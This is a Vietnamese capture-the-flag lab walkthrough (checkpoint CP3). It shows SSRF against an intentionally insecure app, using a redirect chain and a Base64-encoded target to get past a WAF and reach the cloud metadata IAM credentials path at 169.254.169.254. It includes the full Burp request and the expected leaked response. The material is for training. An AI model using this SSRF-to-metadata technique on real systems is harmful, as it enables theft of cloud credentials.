# CP3: Khai thác Diagnostic State để tìm cờ trong `security-credentials/`

## 1. Mục tiêu Kỹ thuật

Từ CP1, chúng ta đã xác định endpoint `/auth/callback` có khả năng thực hiện server-side fetch thông qua tham số `return_url`. Từ CP2, chúng ta biết ứng dụng có giới hạn redirect là **12 hops**, đồng thời bộ lọc WAF chỉ kiểm tra URL ban đầu nên không chặn được đích đến sau nhiều lần chuyển hướng.

Mục tiêu của CP3 là lợi dụng chuỗi redirect để truy cập thư mục credential của IMDS:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Nếu khai thác thành công, response diagnostic sẽ làm lộ tên role/cờ:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

---

## 2. Ý tưởng Khai thác

Ứng dụng MangaSync ở chế độ insecure sử dụng bảng trạng thái redirect nội bộ. Một số mã redirect phổ biến như `301`, `302`, `303`, `304` được xử lý bình thường. Tuy nhiên, khi gặp mã redirect không có trong bảng, ví dụ `305`, ứng dụng rơi vào **diagnostic state** với lý do:

```text
undefined redirect transition
```

Điểm yếu quan trọng là sau khi đã rơi vào diagnostic state, ứng dụng vẫn tiếp tục follow các redirect còn lại. Khi request cuối cùng chạm IMDS, toàn bộ redirect chain, bao gồm body trả về từ IMDS, bị đưa vào diagnostic report.

> [!IMPORTANT]
> Đây không phải là truy cập trực tiếp vào `169.254.169.254`. URL ban đầu vẫn trỏ đến `redirect-server:5000`, còn đích IMDS được giấu trong tham số `to` dạng Base64 URL-safe.

---

## 3. Chuẩn bị Payload

### Bước 1: Mã hóa endpoint credential directory

Target cần truy cập:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Base64 URL-safe tương ứng:

```text
aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8
```

### Bước 2: Chọn số hop phù hợp

Trong CP2, ta xác định `MAXREDIRS = 12`, vì vậy payload phải dùng số hop nhỏ hơn 12.

Với redirect-server mặc định:

* `stopAt=7` tạo chuỗi redirect đủ dài để đi qua mã `305`.(Bạn có thể thử tới 10)
* Mã `305` kích hoạt diagnostic state.
* Hop cuối cùng vẫn kịp chuyển đến IMDS trước khi chạm giới hạn redirect.

---

## 4. Thực hiện trên Burp Suite

### Bước 1: Gửi request qua Repeater

Dán request sau vào **Repeater** và bấm **Send**:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8%26stopAt%3D7 HTTP/1.1
Host: localhost:5003
Connection: close
```

### Bước 2: Kiểm tra diagnostic report

Response mong đợi có dạng:

```http
HTTP/1.1 502 Bad Gateway
Content-Type: application/json; charset=utf-8

{
  "ok": false,
  "error": "upstream diagnostic report",
  "capturedAtHop": 3,
  "reason": "undefined redirect transition",
  "chain": [...]
}
```

Trong phần `chain`, tìm entry cuối có URL trỏ đến:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Body của entry này sẽ chứa cờ:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

---

## 5. Kết quả Phân tích

Khi tìm trong response bằng Burp Search với từ khóa:

```text
FLAG{
```

ta thu được:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

**Kết luận:** CP3 chứng minh có thể dùng redirect loop để vượt qua WAF blacklist, kích hoạt diagnostic state, rồi làm lộ dữ liệu trong thư mục `security-credentials/` của IMDS.

> [!NOTE]
> Nếu response chỉ trả về `upstream manifest is invalid` mà không có diagnostic report, chuỗi redirect chưa đi qua status không được định nghĩa. Hãy kiểm tra lại `stopAt=7` và đảm bảo đang dùng redirect-server mặc định trong lab.
